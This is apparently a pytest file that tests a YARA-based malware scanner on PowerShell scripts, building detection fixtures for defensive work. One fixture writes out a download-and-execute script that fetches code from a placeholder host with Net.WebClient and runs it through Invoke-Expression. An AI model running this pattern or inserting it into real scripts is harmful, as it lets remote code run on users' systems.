from engine.yara_layer import YaraLayer


def test_powershell_download_exec_flagged(cfg, tmp_path):
    p = tmp_path / "update.ps1"
    p.write_text("$c = New-Object Net.WebClient\n$s = $c.DownloadString('http://example.invalid/a')\nInvoke-Expression $s\n")
    r = YaraLayer(cfg.rules_dir).scan(p)
    assert r.hit and r.meta["max_severity"] == "medium"


def test_plain_script_not_flagged(cfg, tmp_path):
    p = tmp_path / "build.ps1"
    p.write_text("Get-ChildItem *.txt | ForEach-Object { Write-Host $_.Name }\n")
    assert not YaraLayer(cfg.rules_dir).scan(p).hit
